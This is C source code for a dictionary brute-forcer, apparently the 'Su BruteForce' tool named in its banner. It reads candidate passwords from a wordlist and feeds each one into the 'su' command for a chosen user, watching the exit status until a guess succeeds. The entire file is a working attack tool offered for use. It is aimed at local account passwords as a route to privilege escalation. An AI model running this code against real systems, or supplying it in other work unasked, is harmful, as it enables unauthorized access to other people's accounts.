#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <signal.h>
#include <sys/wait.h>
#include <sys/time.h>
#include <errno.h>

#define TIMEOUT_SEC 0
#define TIMEOUT_USEC 100000 

void print_usage(const char *progname) {
    fprintf(stderr, "\033[1;33mUsage: %s USER DICTIONARY\033[0m\n", progname);
    fprintf(stderr, "\033[1;31mBoth username and dictionary file must be provided.\033[0m\n");
    exit(EXIT_FAILURE);
}


void print_banner(void) {
    printf("\033[1;34m\n");
    printf("******************************************************\n");
    printf("*\033[1;33m             ┏┓┳┳  ┳┓       ┏┓                      \033[1;34m*\n");
    printf("*\033[1;33m             ┗┓┃┃  ┣┫┏┓┓┏╋┏┓┣ ┏┓┏┓┏┏┓               \033[1;34m*\n");
    printf("*\033[1;33m             ┗┛┗┛  ┻┛┛ ┗┻┗┗ ┻ ┗┛┛ ┗┗                \033[1;34m*\n");
    printf("******************************************************\n");
    printf("* \033[1;32mCreated By :                                       \033[1;34m*\n");
    printf("*\033[1;33m  ElPinguinoDeMario (@maalfer)                      \033[1;34m*\n");
    printf("*\033[1;33m  Jordi Serrano     (@j0rd1s3rr4n0)                 \033[1;34m*\n");
    printf("* Github: \033[1;33m https://github.dev/Maalfer/Sudo_BruteForce\033[1;34m*\n");
    printf("******************************************************\n");
    printf("\033[0m\n");
}

void handle_sigint(int signum) {
    (void)signum; 
    printf("\033[1;31m\nTerminating the program\n\033[0m");
    exit(EXIT_SUCCESS);
}

int main(int argc, char *argv[]) {
    if (argc != 3) {
        print_usage(argv[0]);
    }


    if (signal(SIGINT, handle_sigint) == SIG_ERR) {
        perror("Error installing SIGINT handler");
        exit(EXIT_FAILURE);
    }

    const char *user = argv[1];
    const char *dictionary = argv[2];

    FILE *fp = fopen(dictionary, "r");
    if (!fp) {
        perror("Error opening dictionary file");
        exit(EXIT_FAILURE);
    }

    print_banner();

    char *line = NULL;
    size_t len = 0;
    ssize_t read;


    while ((read = getline(&line, &len, fp)) != -1) {
    
        if (read > 0 && line[read - 1] == '\n') {
            line[read - 1] = '\0';
        }

        printf("Trying password: %s\n", line);
        fflush(stdout);

        int pipefd[2];
        if (pipe(pipefd) == -1) {
            perror("Error creating pipe");
            free(line);
            fclose(fp);
            exit(EXIT_FAILURE);
        }

        pid_t pid = fork();
        if (pid < 0) {
            perror("Error during fork");
            free(line);
            fclose(fp);
            exit(EXIT_FAILURE);
        } else if (pid == 0) {
        
            close(pipefd[1]); 
            if (dup2(pipefd[0], STDIN_FILENO) == -1) {
                perror("Error in dup2");
                exit(EXIT_FAILURE);
            }
            close(pipefd[0]);

        
            struct itimerval timer;
            timer.it_value.tv_sec = TIMEOUT_SEC;
            timer.it_value.tv_usec = TIMEOUT_USEC;
            timer.it_interval.tv_sec = 0;
            timer.it_interval.tv_usec = 0;
            if (setitimer(ITIMER_REAL, &timer, NULL) == -1) {
                perror("Error setting timer");
                exit(EXIT_FAILURE);
            }

        
            execlp("su", "su", user, "-c", "echo Hello", (char *)NULL);
            perror("Error executing 'su'");
            exit(EXIT_FAILURE);
        } else {
        
            close(pipefd[0]); 

        
            if (write(pipefd[1], line, strlen(line)) == -1) {
                perror("Error writing to pipe");
            }
            if (write(pipefd[1], "\n", 1) == -1) {
                perror("Error writing to pipe");
            }
            close(pipefd[1]);

        
            int status;
            double elapsed = 0.0;
            const int interval_us = 10000; 
            int child_finished = 0;

            while (elapsed < (TIMEOUT_USEC / 1000000.0)) {
                pid_t result = waitpid(pid, &status, WNOHANG);
                if (result == pid) {
                    child_finished = 1;
                    break;
                }
                usleep(interval_us);
                elapsed += interval_us / 1000000.0;
            }

        
            if (!child_finished) {
                kill(pid, SIGKILL);
                waitpid(pid, &status, 0);
            }

        
            if (WIFEXITED(status) && WEXITSTATUS(status) == 0) {
            
                printf("\033[H\033[J");
                printf("\033[1;32mPassword found \033[0mfor user \033[1;33m%s\033[0m: \033[1;33m%s\033[0m\n", user, line);
                break;
            }
        }
    }

    free(line);
    fclose(fp);
    return 0;
}
